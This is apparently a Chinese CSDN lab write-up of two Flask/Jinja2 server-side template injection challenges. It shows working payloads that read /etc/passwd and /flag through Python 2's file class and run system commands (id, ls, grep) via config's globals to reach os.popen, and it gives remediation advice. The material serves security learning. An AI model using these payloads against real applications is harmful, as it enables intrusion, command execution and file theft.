---
link: https://blog.csdn.net/2403_88102829/article/details/172695320
title: web从浅到深——Python2 SSTI文件读取/Flask SSTI命令执行
description: 文章浏览阅读29次。本文深入剖析Flask框架下Jinja2模板引擎的SSTI漏洞，涵盖Python2环境下的任意文件读取（通过file类继承链）和Python3环境下的命令执行（通过config→os模块调用），详细说明指纹识别、对象链挖掘、自动化工具验证及关键修复措施，强调模板与数据分离的核心防御原则。
keywords: 前端,flask,python,ssti,web安全,网络安全
author: Le_ee
date: 2026-12-18T12:49:36.000Z
publisher: CSDN博客
stats: paragraph=125 sentences=73, words=306
---

<meta name="referrer" content="no-referrer"/>

### 七：Python2 SSTI 文件读取

Python 2 Jinja2 SSTI：任意文件读取

页面要求通过 /login?name= 传入名字，并把内容显示在 Welcome 后面。先判断它是普通字符串回显，还是被模板引擎重新解释。

环境：本地靶场 http://192.168.145.1:8113/ 。

#### 用简单表达式确认 SSTI

访问首页，页面提示把 name 传给 /login：

![](https://i-blog.csdnimg.cn/direct/ac880d6c6a4e4c42975b49ba748449f3.png#pic_center)

图 1

先传入普通值 name=1，页面把它原样回显在 Welcome 后面：

![](https://i-blog.csdnimg.cn/direct/cd2e28d979484c3fa42bdff1a08eb46e.png#pic_center)

图 2

换成模板表达式：

```
/login?name={{7*7}}
```

![](https://i-blog.csdnimg.cn/direct/3eee972cabd8475ab82769e419c6569d.png#pic_center)

图 3

页面返回 49，说明输入进入了模板表达式。再用 whatweb 看指纹：

![](https://i-blog.csdnimg.cn/direct/9839249fb82145fab38ac027d59a482f.png#pic_center)

图 4

响应头同时显示 Werkzeug/1.0.1 Python/2.7.18，可以确认这是 Python 2 环境下的 Flask/Jinja2。

#### 从对象继承链找到 file 类

Python 对象可以通过类和继承关系访问 object 的子类列表。先在隔离靶场中输出：

```
{{ ''.__class__.__mro__[2].__subclasses__() }}
```

![](https://i-blog.csdnimg.cn/direct/4cbe116d5e2b49acb6859ef2117b66f9.png#pic_center)

图 5

题目环境中，file 类位于下标 40。这个下标并不固定，Python 版本、已加载模块和运行顺序都会影响列表，所以应以当前环境输出为准。

Python 2 的 file 类可以直接打开文件：

```
{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}
```

![](https://i-blog.csdnimg.cn/direct/09b578b095f04effa84172265c2c911a.png#pic_center)

图 6

确认文件读取后，再检查题目常见位置，最终 /flag 命中：

```
{{ ''.__class__.__mro__[2].__subclasses__()[40]('/flag').read() }}
```

![](https://i-blog.csdnimg.cn/direct/5deb90fda64a435395a5684cb9f24552.png#pic_center)

图 7

用 sstimap 交叉验证，也会把参数识别为 Jinja2 注入点：

![](https://i-blog.csdnimg.cn/direct/13b41076e03344b58959647caac85d96.png#pic_center)

图 8

在它的交互 shell 里可以复现同样的读取：

![](https://i-blog.csdnimg.cn/direct/fdc3f29c5a134c66a140dfac3531a6e0.png#pic_center)

图 9

#### 为什么 Python 版本很重要

Python 3 中已没有 Python 2 的内置 file 类型，因此同一条利用链不能照搬。SSTI 分析前应先识别模板引擎和运行版本，再判断当前上下文中哪些对象可达。

#### 修复方式

不要把用户输入拼接进模板字符串。应使用固定模板，并把输入作为普通变量传递：

```
return render_template("welcome.html", name=user_input)
```

模板里再通过 {{ name }} 输出，并保持自动转义。沙箱和关键字过滤可以作为补充，但不能替代正确的数据与模板分离。

#### 小结

SSTI 的第一步永远是低风险表达式探测，确认后再结合引擎、版本和上下文分析对象链。记住固定下标意义不大，理解 __mro__() 与 __subclasses__() 的关系更重要。

### 八：Flask SSTI 命令执行

Flask/Jinja2 SSTI：从模板探测到命令执行

这道题运行在 Flask 2.2.3、Python 3.7 环境中。用户输入被直接拼进 Jinja2 模板，最终可以从模板上下文访问 Python 模块并执行系统命令。

环境：本地靶场 http://192.168.145.1:8114/ 。以下仅用于授权实验环境。

#### 指纹识别与漏洞确认

Wappalyzer 直接识别出 Flask 2.2.3 与 Python 3.7：

![](https://i-blog.csdnimg.cn/direct/cf7e0d4df84f4c2e8aca3c0c1e5fabc0.png#pic_center)

图 1

用 whatweb 查看响应头也能得到相同结论：

![](https://i-blog.csdnimg.cn/direct/99aeed01702c4bdc8ccd5bb76f008132.png#pic_center)

图 2

响应头中的 Werkzeug 通常意味着应用使用 Flask 技术栈。页面接收 GET 参数 password 并回显内容：

![](https://i-blog.csdnimg.cn/direct/b51944eb3a2d425ba78f3a70e73faa6e.png#pic_center)

图 3

先提交最简单的 Jinja2 表达式 {{ 7 * 7 }}：

![](https://i-blog.csdnimg.cn/direct/af6acb893bde4e4888374fbb99996bb0.png#pic_center)

图 4

![](https://i-blog.csdnimg.cn/direct/4fc533a5ad8f46ed94cbc9024a3fc2ba.png#pic_center)

图 5

返回 49，说明表达式被服务端模板求值。再测试 {{ 7 * '7' }} 会得到重复字符串，可进一步辅助识别 Jinja2/Python 语义：

![](https://i-blog.csdnimg.cn/direct/4141ff5f532244229fe2a42bad60db92.png#pic_center)

图 6

在 URL 中发送时，应对花括号、方括号和引号进行正确编码，避免客户端或代理提前处理。

#### 从 config 走到 os 模块

Flask 模板上下文中的 config 是一个 Python 对象。题目环境中可以沿着它的类、初始化函数和全局变量访问 os：

```
{{ config.__class__.__init__.__globals__['os'] }}
```

![](https://i-blog.csdnimg.cn/direct/e84884c2d5bc4816be20ba5642758d9a.png#pic_center)

图 7

页面返回 os 模块信息，说明对象链可用。随后在靶场中调用：

```
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

![](https://i-blog.csdnimg.cn/direct/5e0972c21fbe40afb9d465a44044dcb3.png#pic_center)

图 8

![](https://i-blog.csdnimg.cn/direct/4bbf02a61a7e4f80a6af9c544c291563.png#pic_center)

图 9

返回 uid=0(root)，确认模板注入已经达到系统命令执行。

#### 定位应用文件

先列出 /app ：

```
{{ config.__class__.__init__.__globals__['os'].popen('ls -la /app').read() }}
```

![](https://i-blog.csdnimg.cn/direct/8a67734673c54bb789c5c4562dddef5b.png#pic_center)

图 10

目录中能看到 server.py、entrypoint.sh 和 Dockerfile。继续在靶场范围内搜索 flag：

```
{{ config.__class__.__init__.__globals__['os'].popen('grep -ri flag /app').read() }}
```

![](https://i-blog.csdnimg.cn/direct/382aee42a957407eb7d43949ba6a82a0.png#pic_center)

图 11

最终在应用文件中得到题目结果：

```
flag{593483079f9425f73bb30f69}
```

#### 自动化工具的定位

sstimap、tplmap 等工具可以用于授权环境的验证，但它们更适合在手工确认参数和模板引擎之后使用。tplmap 对 password 参数的检测结果：

![](https://i-blog.csdnimg.cn/direct/33718c555f544e6b96d80613910568f4.png#pic_center)

图 12

它的 shell 模式里同样列出 /app 并搜索到 flag，与手工结果一致：

![](https://i-blog.csdnimg.cn/direct/efe413c2b6894da7a67487cd69534ba2.png#pic_center)

图 13

自动化工具给出结果时，仍应回到应用上下文核对真实漏洞点，避免把反射、报错或网络抖动误判为 RCE。

#### 修复方式

根治方法是使用固定模板并通过变量传值，绝不把用户输入当作模板源码。还应减少模板上下文中的高权限对象、以低权限账户运行应用、使用容器和文件权限限制影响范围，并关闭生产环境调试信息。

#### 小结

这条利用链可以概括为：表达式探测 → 模板引擎识别 → 上下文对象分析 → 模块访问 → 命令执行。真正的漏洞不是 Jinja2 支持表达式，而是应用把不可信输入拼进了待编译的模板。
